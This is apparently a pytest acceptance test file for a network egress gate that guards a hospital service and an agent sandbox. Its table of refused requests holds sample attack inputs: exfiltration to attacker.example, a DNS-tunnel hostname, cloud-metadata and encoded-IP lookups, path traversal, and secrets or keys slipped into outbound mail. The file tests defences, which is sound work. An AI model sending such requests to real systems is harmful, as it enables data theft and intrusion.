"""NET dev-mode acceptance tests (specs/04-NET.md, "NET tests"), on policy.py and gate.py with a fake resolver."""
import base64
import json
from pathlib import Path

import pytest

from net import gate as gate_mod
from net.policy import RateCounter, Request, decide, load

ROOT = Path(__file__).resolve().parents[2]
CANARY = "CANARY-NETTEST-5Q7W-31"  # synthetic
MAIL_KEY, FAX_KEY = "synthetic-mail-key-0001", "synthetic-fax-key-0002"
TF_HOST = "tf.example.test"
TF_ADDRESS = "34.120.0.10"  # any public address: the resolver is fake
WORLD = "10.89.80.10"
TWIN, AGENT, VAL = "10.89.78.10", "10.89.81.10", "10.89.82.10"
OUTSIDE_HOSTS = {"mail-gw.hospital.internal", "fax-gw.hospital.internal", "records.hospital.internal"}


class Resolver:
    def __init__(self, answers=None):
        self.calls, self.answers = [], answers or {}

    def __call__(self, host, port):
        self.calls.append(host)
        if host in self.answers:
            return self.answers[host]
        return [WORLD] if host in OUTSIDE_HOSTS else ([TF_ADDRESS] if host == TF_HOST else [])


@pytest.fixture
def env(tmp_path):
    rules = json.loads((ROOT / "net" / "rules" / "rules.json").read_text())
    (tmp_path / "canary").write_text(CANARY + "\n")
    rules["secrets"] = {"files": [str(tmp_path / "canary")],
                        "honeytokens_file": str(ROOT / "net" / "rules" / "honeytokens.txt")}
    (tmp_path / "rules.json").write_text(json.dumps(rules))
    (tmp_path / "layers").mkdir()
    return {"RULES_PATH": str(tmp_path / "rules.json"), "LAYER_STATE_DIR": str(tmp_path / "layers"),
            "MAIL_API_KEY": MAIL_KEY, "FAX_API_KEY": FAX_KEY, "TF_BASE_URL": f"https://{TF_HOST}/v1"}


@pytest.fixture
def check(env):
    policy, rate, resolver = load(env["RULES_PATH"], env), RateCounter(), Resolver()

    def run(req, off=False, now=1000.0, resolve=None):
        return decide(req, policy, off=off, resolve=resolve or resolver, rate=rate, now=now)
    run.resolver = resolver
    return run


def fax(body=b'{"number": "+972-3-555-0101", "body": "summary"}', key=FAX_KEY, path="/send", method="POST",
        client=TWIN, host="fax-gw.hospital.internal"):
    return Request(client, method, host, 80, path, [("Host", host), ("X-Api-Key", key)], body)


def mail(body: str, key=MAIL_KEY):
    data = json.dumps({"to": "gp@clinic.example", "subject": "Summary", "body": body}).encode()
    return Request(TWIN, "POST", "mail-gw.hospital.internal", 80, "/send",
                   [("Host", "mail-gw.hospital.internal"), ("X-Api-Key", key)], data)


def get(host, path="/", client=TWIN, port=80):
    return Request(client, "GET", host, port, path, [("Host", host)])


# Requests that NET on must refuse: tests 2 to 13. Test 14 runs them again with NET off.
REFUSED = {
    "exfil": (get("attacker.example", "/collect?d=x"), "host_not_allowed"),
    "dns_tunnel": (get("aGVsbG8gd29ybGQ.t.attacker.example"), "host_not_allowed"),
    "metadata": (get("169.254.169.254", "/latest/meta-data/"), "ip_literal"),
    "bridge": (get("10.89.78.1"), "ip_literal"),
    "decimal": (get("2852039166"), "ip_literal"),
    "hex": (get("0x7f000001"), "ip_literal"),
    "ipv6": (get("::1"), "ip_literal"),
    "userinfo": (get("user@records.hospital.internal"), "ip_literal"),
    "canary_plain": (mail(f"see {CANARY}"), "secret_in_outbound:exact"),
    "canary_b64": (mail(base64.b64encode(CANARY.encode()).decode()), "secret_in_outbound:base64"),
    "fax_key_to_mail": (mail("hello", key=FAX_KEY), "credential_wrong_host"),
    "mail_key_in_body": (mail(f"key {MAIL_KEY}"), "credential_wrong_host"),
    "query_long": (get("records.hospital.internal", "/?q=" + "a" * 199), "query_too_long"),
    "url_long": (get("records.hospital.internal", "/" + "a" * 520), "url_too_long"),
    "patient_id": (get("records.hospital.internal", "/?q=P-0012"), "patient_id_in_url"),
    "patient_id_encoded": (get("records.hospital.internal", "/?q=P%2D0012"), "patient_id_in_url"),
    "national_id": (get("records.hospital.internal", "/ward-a?n=012345674"), "patient_id_in_url"),
    "get_fax": (fax(method="GET", body=b""), "method_not_allowed"),
    "admin": (fax(path="/admin"), "path_not_allowed"),
    "dotdot": (fax(path="/send/../admin"), "path_not_allowed"),
    "dotdot_encoded": (fax(path="/send/%2e%2e/admin"), "path_not_allowed"),
    "connect_records": (Request(TWIN, "CONNECT", "records.hospital.internal", 443, ""), "connect_not_allowed"),
    "connect_attacker": (Request(TWIN, "CONNECT", "attacker.example", 443, ""), "connect_not_allowed"),
    "unknown_client": (fax(client="10.89.78.99"), "client_unknown"),
    "body_large": (fax(body=b"x" * 65537), "body_too_large"),
    "agent_to_world": (get("records.hospital.internal", client=AGENT), "host_not_allowed"),
    "agent_plain_http_to_tf": (get(TF_HOST, "/v1/models", client=AGENT, port=443), "method_not_allowed"),
    "agent_connect_elsewhere": (Request(AGENT, "CONNECT", "attacker.example", 443, ""), "connect_not_allowed"),
    "twin_to_tf": (Request(TWIN, "CONNECT", TF_HOST, 443, ""), "connect_not_allowed"),
}


def test_1_clean_fax_is_allowed_and_pinned(check):
    d = check(fax())
    assert (d.verdict, d.client, d.destination, d.address) == ("allow", "twin-api", "fax-gw", WORLD)


@pytest.mark.parametrize("name", sorted(REFUSED))
def test_2_to_13_refused(check, name):
    req, reason = REFUSED[name]
    d = check(req)
    assert (d.verdict, d.reason) == ("block", reason)
    assert d.status == 403


@pytest.mark.parametrize("name", ["exfil", "dns_tunnel", "metadata", "decimal", "unknown_client"])
def test_2_3_refused_before_any_lookup(check, name):
    check(REFUSED[name][0])
    assert check.resolver.calls == []


def test_5_rebinding_to_an_outside_address(check):
    d = check(get("records.hospital.internal", "/ward-a"),
              resolve=Resolver({"records.hospital.internal": ["8.8.8.8"]}))
    assert d.reason == "address_not_allowed"
    d = check(get("records.hospital.internal", "/ward-a"),
              resolve=Resolver({"records.hospital.internal": [WORLD, "169.254.169.254"]}))
    assert d.reason == "address_not_allowed"


def test_12_rate_limit_then_allowed_again(check):
    for _ in range(60):
        assert check(fax(), now=1000.0).verdict == "allow"
    assert check(fax(), now=1001.0).reason == "rate_limited"
    assert check(mail("hello"), now=1001.0).verdict == "allow"  # another destination counts apart
    assert check(fax(), now=1061.0).verdict == "allow"


@pytest.mark.parametrize("client", [AGENT, VAL])
def test_model_route_only_by_connect_to_the_tf_host(check, client):
    d = check(Request(client, "CONNECT", TF_HOST, 443, ""))
    assert (d.verdict, d.destination, d.address) == ("allow", "model-api", TF_ADDRESS)
    d = check(Request(client, "CONNECT", TF_HOST, 443, ""),
              resolve=Resolver({TF_HOST: ["10.89.80.10"]}))  # a private answer for a public host
    assert d.reason == "address_not_allowed"


def test_model_route_closed_without_tf_base_url(env):
    policy = load(env["RULES_PATH"], {**env, "TF_BASE_URL": ""})
    d = decide(Request(AGENT, "CONNECT", TF_HOST, 443, ""), policy, off=False, resolve=Resolver(),
               rate=RateCounter(), now=0)
    assert d.reason == "connect_not_allowed"


@pytest.mark.parametrize("name", sorted(set(REFUSED) - {"twin_to_tf"}))  # the model host: next test
def test_14_off_forwards_everything_to_world_only(check, name):
    resolver = Resolver()
    d = check(REFUSED[name][0], off=True, resolve=resolver)
    assert (d.verdict, d.reason, d.address) == ("allow", "layer_off", WORLD)
    assert resolver.calls == []  # with NET off nothing is looked up either: there is no real internet behind it


def test_14_off_keeps_the_model_route(check):
    d = check(Request(AGENT, "CONNECT", TF_HOST, 443, ""), off=True)
    assert (d.verdict, d.reason, d.address) == ("allow", "layer_off", TF_ADDRESS)


def test_14_switch_flips_with_no_restart(env):
    g = gate_mod.Gate(env, log=Recorder(), resolver=Resolver())
    switch = Path(env["LAYER_STATE_DIR"]) / "disable_layers.env"
    req = REFUSED["exfil"][0]
    assert g.check(req).reason == "host_not_allowed"
    switch.write_text("DISABLE_LAYERS=SAN,NET\n")
    assert g.check(req).reason == "layer_off"
    switch.write_text("DISABLE_LAYERS=SAN\n")
    assert g.check(req).reason == "host_not_allowed"


def test_15_broken_rules(env):
    g = gate_mod.Gate(env, log=Recorder(), resolver=Resolver())
    Path(env["RULES_PATH"]).write_text("{not json")
    d = g.check(fax())
    assert (d.verdict, d.reason, d.status) == ("error", "rules_unavailable", 503)
    with pytest.raises(gate_mod.RulesError):  # and net-proxy refuses to start on them
        gate_mod.Gate(env, log=Recorder())


def test_15_missing_canary_fails_closed(env, tmp_path):
    (tmp_path / "canary").unlink()
    with pytest.raises(gate_mod.RulesError):
        gate_mod.Gate(env, log=Recorder())


def test_16_hosts_do_not_drift_from_twin():
    net = json.loads((ROOT / "net" / "rules" / "rules.json").read_text())
    twin = json.loads((ROOT / "twin" / "rules" / "rules.json").read_text())
    twin_hosts = set(twin["read_hosts"]) | {h for t in twin["tools"].values() for h in t.get("hosts", [])}
    reach = set(net["clients"]["twin-api"]["may_reach"])
    assert {net["destinations"][d]["host"] for d in reach} == twin_hosts
    assert {d["host"] for d in net["destinations"].values() if d.get("credential")} == set(twin["credentials"].values())


def test_17_request_header_reaches_the_log_only(env):
    log = Recorder()
    g = gate_mod.Gate(env, log=log, resolver=Resolver())
    req = REFUSED["exfil"][0]
    req.headers.append(("X-Hagever-Request", "req-7f3a"))
    g.report(req, g.check(req))
    (e,) = log.events
    assert (e["layer"], e["request_id"], e["verdict"], e["reasons"]) == ("NET", "req-7f3a", "block",
                                                                         ["host_not_allowed"])
    assert e["touched"] == [{"kind": "url", "id": "http://attacker.example/collect", "how": "target"}]  # no query
    assert gate_mod.REQUEST_HEADER == "x-hagever-request"  # the addon strips it before forwarding


def test_log_event_is_valid_for_log_api(env):
    from auditlog.api import Event
    g = gate_mod.Gate(env, log=Recorder(), resolver=Resolver())
    for req in (fax(), REFUSED["exfil"][0], REFUSED["connect_attacker"][0]):
        Event.model_validate({"event_id": "00000000-0000-4000-8000-000000000000",
                              **gate_mod.event(req, g.check(req))})


def test_blocked_body_names_net():
    req, _ = REFUSED["exfil"]
    body = json.loads(gate_mod.blocked_body(req, gate_mod.Decision("block", "host_not_allowed")))
    assert body == {"blocked_by": "NET", "reason": "host_not_allowed", "host": "attacker.example"}


class Recorder:
    def __init__(self):
        self.events = []

    def emit(self, event):
        self.events.append(event)
